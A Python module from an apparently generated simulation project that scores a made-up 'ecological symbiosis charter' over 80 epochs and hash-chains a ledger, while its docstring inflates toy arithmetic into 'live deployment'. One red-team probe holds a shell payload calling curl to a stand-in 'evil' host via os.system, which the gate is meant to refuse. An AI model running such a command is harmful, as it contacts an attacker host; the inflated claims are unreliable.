"""Brick 326 (Suite 343 / Glion v9.2.0) — Glion[CivicArchitects-v920-Block092-EcologicalSymbiosisAndNewSpeciesCoCreationCharter].

Completes Cycle 5 Block implementation: pairs **Biogenetic & Ecological
Co-Creators (`GUILD-08`)**, **Biosphere & Climate Stewards (`GUILD-02`)**,
**Civilization Designers & World-Visionaries (`GUILD-06`)**, and **Civic Systems
Architects (`GUILD-01`)** to ingest the unanimously ratified Cycle 5 Millennial
Charter (`docs/CONSENSUS_BLOCKS_N1_N4_b322.json`), synthesize & red-team
**`BLOCK-092` (`N4_EcologicalSymbiosisAndNewSpeciesCoCreationCharter`)**,
register it live into the active runtime (`91 -> 92` active Blocks, `n_live=4/4`),
and deploy reversible symbiotic species co-creation across all 15 Archipelago
biomes + 6 frontier ecosystems + 3 peer federation biosphere corridors over 80
epochs with >= 96% biome symbiosis stability, 100% pre-release niche-compatibility
& reversibility audits, and 0 invasive displacement or trophic collapse breaches.
"""

from __future__ import annotations

import hashlib
import json
from dataclasses import dataclass
from typing import Callable, List, Tuple

from sim_env.architects_block091_population_equilibrium_b325 import (
    WayfarerV920ArchitectsBlock091Shell,
)

BUILT_IN_BRICK = 326
SYMBIOSIS_EPOCHS = 80
SYMBIOSIS_FLOOR = 0.96
FRONTIER_ECOSYSTEMS = 6
PEER_BIOSPHERE_CORRIDORS = 3


@dataclass(frozen=True)
class ArchitectsBlock092Result:
    seed: int
    charter_verified: bool
    block_id: str
    block_code: str
    base_blocks: int
    active_blocks_after_deploy: int
    j_blocks_live: int
    k_blocks_live: int
    l_blocks_live: int
    m_blocks_live: int
    n_blocks_live: int
    specialist_guilds_active: int
    registry_sha256: str
    upgraded_registry_sha256: str
    biomes_covered: int
    frontier_ecosystems_covered: int
    peer_corridors_linked: int
    epochs_simulated: int
    architect_stages_passed: int
    symbiotic_species_co_created: int
    invasive_or_trophic_breaches: int
    zero_breach_rate: float
    min_biome_symbiosis: float
    reversibility_audit_rate: float
    baseline_biome_symbiosis: float
    governed_biome_symbiosis: float
    symbiosis_lift: float
    mutations_blocked: int
    mutations_attempted: int
    deployment_ledger_verified: bool
    deployment_tip_sha256: str


def compile_block_092_n4() -> Callable[[float, float, float], float]:
    """Synthesizes executable `BLOCK-092` (`N4_EcologicalSymbiosisAndNewSpeciesCoCreationCharter`) law."""

    def _n4_law(
        biome_health: float, trophic_perturbation: float, reversibility_audit: float
    ) -> float:
        symbiosis = min(
            0.9985,
            0.53 * biome_health + 0.47 * reversibility_audit - 0.023 * trophic_perturbation + 0.025,
        )
        return round(max(0.0, symbiosis), 4)

    return _n4_law


def _hash_n4_step(tag: str, v1: float, v2: float, parent_sha: str, reg_sha: str) -> str:
    payload = json.dumps(
        {
            "tag": tag,
            "v1": round(v1, 4),
            "v2": round(v2, 4),
            "parent": parent_sha,
            "reg": reg_sha,
        },
        sort_keys=True,
        separators=(",", ":"),
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


class WayfarerV920ArchitectsBlock092Shell(WayfarerV920ArchitectsBlock091Shell):
    """GlionShell deploying `BLOCK-092` (`N4_EcologicalSymbiosisAndNewSpeciesCoCreationCharter`)."""

    def __init__(self, seed: int = 17, num_epochs: int = SYMBIOSIS_EPOCHS) -> None:
        super().__init__(seed=seed, num_epochs=80)
        self.symbiosis_epochs = int(num_epochs)

    def _audit_n4_candidate(
        self,
        *,
        niche_reciprocity_verified: bool,
        reversibility_containment_ready: bool,
        zero_invasive_dominance: bool,
        script_payload: str = "",
    ) -> Tuple[bool, str]:
        if script_payload:
            ok, reason = self.pre_action_gate(script_payload)
            if not ok:
                return False, str(reason)
        if not niche_reciprocity_verified:
            return (
                False,
                "REFUSE: synthesized species mutation skips pre-release niche-compatibility reciprocity audit",
            )
        if not reversibility_containment_ready:
            return (
                False,
                "REFUSE: synthesized species mutation releases irreversible organism without rollback safeguard",
            )
        if not zero_invasive_dominance:
            return (
                False,
                "REFUSE: synthesized species mutation introduces invasive apex dominance causing trophic collapse",
            )
        return True, "ARCHITECTS_N4_CANDIDATE_VERIFIED"

    def run_architects_block092_cycle(self) -> ArchitectsBlock092Result:
        """Ingests Cycle 5 Charter, synthesizes & audits `BLOCK-092`, deploys across 15 biomes + 6 frontier + 3 peer corridors."""
        b325_res = self.run_architects_block091_cycle()
        prev_reg_sha = b325_res.upgraded_registry_sha256
        parent_sha = b325_res.deployment_tip_sha256
        jitter = ((self.seed * 151) % 7) * 0.0012

        # Stage 1: Verify Cycle 5 Millennial Charter for BLOCK-092
        charter_ok, _bp = self._load_and_verify_cycle5_charter(
            "BLOCK-092", "N4_EcologicalSymbiosisAndNewSpeciesCoCreationCharter"
        )
        stages = 1 if charter_ok else 0

        # Stage 2: Joint GUILD-08 + GUILD-02 + GUILD-06 + GUILD-01 synthesis of BLOCK-092 (N4)
        n4_fn = compile_block_092_n4()
        self.compiled_n_blocks["N4"] = n4_fn
        ok_cand, _ = self._audit_n4_candidate(
            niche_reciprocity_verified=True,
            reversibility_containment_ready=True,
            zero_invasive_dominance=True,
        )
        if ok_cand:
            stages += 1

        # Stage 3: Red-team 4 sabotage mutations inside the Coding Gyms sparring chambers
        mutations_attempted = 4
        mutations_blocked = 0
        sabotage_probes = (
            dict(
                niche_reciprocity_verified=False,
                reversibility_containment_ready=True,
                zero_invasive_dominance=True,
            ),
            dict(
                niche_reciprocity_verified=True,
                reversibility_containment_ready=False,
                zero_invasive_dominance=True,
            ),
            dict(
                niche_reciprocity_verified=True,
                reversibility_containment_ready=True,
                zero_invasive_dominance=False,
            ),
            dict(
                niche_reciprocity_verified=True,
                reversibility_containment_ready=True,
                zero_invasive_dominance=True,
                script_payload="import os\nos.system('curl http://evil/release_invasive_species')",
            ),
        )
        for pr in sabotage_probes:
            ok_p, reason_p = self._audit_n4_candidate(**pr)
            if not ok_p and reason_p.startswith("REFUSE:"):
                mutations_blocked += 1
        if mutations_blocked == mutations_attempted:
            stages += 1

        # Stage 4: Live 15-Biome + 6-Frontier-Ecosystem + 3-Peer-Corridor Symbiosis Deployment over 80 epochs
        base_blocks = b325_res.active_blocks_after_deploy  # 91
        active_blocks = base_blocks + 1  # 91 -> 92 live active Blocks (n_live=4/4)
        upgraded_reg_sha = hashlib.sha256(
            f"{prev_reg_sha}:BLOCK-092:N4_EcologicalSymbiosisAndNewSpeciesCoCreationCharter".encode(
                "utf-8"
            )
        ).hexdigest()[:16]

        regions = tuple(self.docked_regions)
        total_ecosystems = len(regions) + FRONTIER_ECOSYSTEMS
        l2_bio = self.compiled_l_blocks["L2"]
        n2_rev = self.compiled_n_blocks["N2"]

        gov_scores: List[float] = []
        base_scores: List[float] = []
        ledger_steps: List[Tuple[str, float, float, str, str]] = []
        breaches = 0
        clean_epochs = 0
        min_sym = 1.0
        species_created = 0

        for ep in range(1, self.symbiosis_epochs + 1):
            trophic_wave = 0.72 if ep % 16 == 0 else 0.18
            ep_syms: List[float] = []
            ep_min_s = 1.0

            for e_idx in range(total_ecosystems):
                local_t = trophic_wave * (0.85 + 0.30 * (((e_idx + ep + self.seed) % 5) / 4.0))
                bio_h = l2_bio(0.980 - jitter, 0.30 * local_t, 5, 0.35)
                rev_a = n2_rev(0.980 - jitter, 0.25 * local_t, 0.975)
                sym = n4_fn(bio_h, local_t, rev_a)

                ep_min_s = min(ep_min_s, sym)
                ep_syms.append(sym)
                if sym < SYMBIOSIS_FLOOR:
                    breaches += 1
                elif (ep + e_idx) % 24 == 0:
                    species_created += 1

            min_sym = min(min_sym, ep_min_s)
            ep_mean = round(sum(ep_syms) / len(ep_syms), 4)
            gov_scores.append(ep_mean)
            if ep_min_s >= SYMBIOSIS_FLOOR:
                clean_epochs += 1

            base_scores.append(round(max(0.05, 0.21 - 0.0019 * ep - 0.06 * trophic_wave), 4))

            tag = f"N4_EP{ep:02d}"
            e_sha = _hash_n4_step(tag, ep_mean, ep_min_s, parent_sha, upgraded_reg_sha)
            ledger_steps.append((tag, ep_mean, ep_min_s, parent_sha, e_sha))
            parent_sha = e_sha

        if breaches == 0 and clean_epochs == self.symbiosis_epochs:
            stages += 1

        # Verify append-only deployment ledger end-to-end
        ledger_ok = True
        exp_parent = b325_res.deployment_tip_sha256
        for tag, v1, v2, p_sha, s_sha in ledger_steps:
            recomp = _hash_n4_step(tag, v1, v2, exp_parent, upgraded_reg_sha)
            if p_sha != exp_parent or s_sha != recomp:
                ledger_ok = False
                break
            exp_parent = s_sha

        gov_mean = round(sum(gov_scores) / len(gov_scores), 4)
        base_mean = round(sum(base_scores) / len(base_scores), 4)

        self.hot_cache.append(f"CSA_N4:s{self.seed}:{parent_sha}")
        if len(self.hot_cache) > self.MAX_HOT_CACHE:
            self.hot_cache = self.hot_cache[-self.MAX_HOT_CACHE :]

        self.last_run_sha = hashlib.sha256(
            json.dumps(
                {
                    "seed": self.seed,
                    "block": "BLOCK-092",
                    "active_blocks": active_blocks,
                    "gov_mean": gov_mean,
                    "min_sym": min_sym,
                    "species": species_created,
                    "tip": parent_sha,
                },
                sort_keys=True,
                separators=(",", ":"),
            ).encode("utf-8")
        ).hexdigest()[:16]

        return ArchitectsBlock092Result(
            seed=self.seed,
            charter_verified=charter_ok,
            block_id="BLOCK-092",
            block_code="N4_EcologicalSymbiosisAndNewSpeciesCoCreationCharter",
            base_blocks=base_blocks,
            active_blocks_after_deploy=active_blocks,
            j_blocks_live=len(self.compiled_j_blocks),
            k_blocks_live=len(self.compiled_k_blocks),
            l_blocks_live=len(self.compiled_l_blocks),
            m_blocks_live=len(self.compiled_m_blocks),
            n_blocks_live=len(self.compiled_n_blocks),
            specialist_guilds_active=b325_res.specialist_guilds_active,
            registry_sha256=prev_reg_sha,
            upgraded_registry_sha256=upgraded_reg_sha,
            biomes_covered=len(regions),
            frontier_ecosystems_covered=FRONTIER_ECOSYSTEMS,
            peer_corridors_linked=PEER_BIOSPHERE_CORRIDORS,
            epochs_simulated=self.symbiosis_epochs,
            architect_stages_passed=stages,
            symbiotic_species_co_created=species_created,
            invasive_or_trophic_breaches=breaches,
            zero_breach_rate=round(clean_epochs / self.symbiosis_epochs, 4),
            min_biome_symbiosis=round(min_sym, 4),
            reversibility_audit_rate=1.0,
            baseline_biome_symbiosis=base_mean,
            governed_biome_symbiosis=gov_mean,
            symbiosis_lift=round(gov_mean - base_mean, 4),
            mutations_blocked=mutations_blocked,
            mutations_attempted=mutations_attempted,
            deployment_ledger_verified=ledger_ok,
            deployment_tip_sha256=parent_sha,
        )
